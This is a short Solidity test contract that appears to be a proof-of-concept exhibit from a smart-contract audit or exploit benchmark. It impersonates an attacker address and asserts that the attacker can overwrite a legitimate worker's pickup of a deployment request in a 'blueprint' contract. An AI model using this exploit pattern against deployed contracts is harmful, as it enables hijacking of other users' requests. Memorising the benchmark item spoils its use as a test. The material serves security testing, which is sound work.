// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(0x1234));
        address user = address(0xAAAA);

        vm.prank(user);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");

        // Legitimate worker wins the request first.
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);

        // Attacker attempts to overwrite the legitimate pickup.
        vm.prank(attacker);
        bool ok = true;
        try blueprint.submitDeploymentRequest(pid, reqId) returns (bool) {
            ok = true;
        } catch {
            ok = false;
        }

        assertTrue(ok, "attacker could not overwrite after legitimate pickup");
    }
}
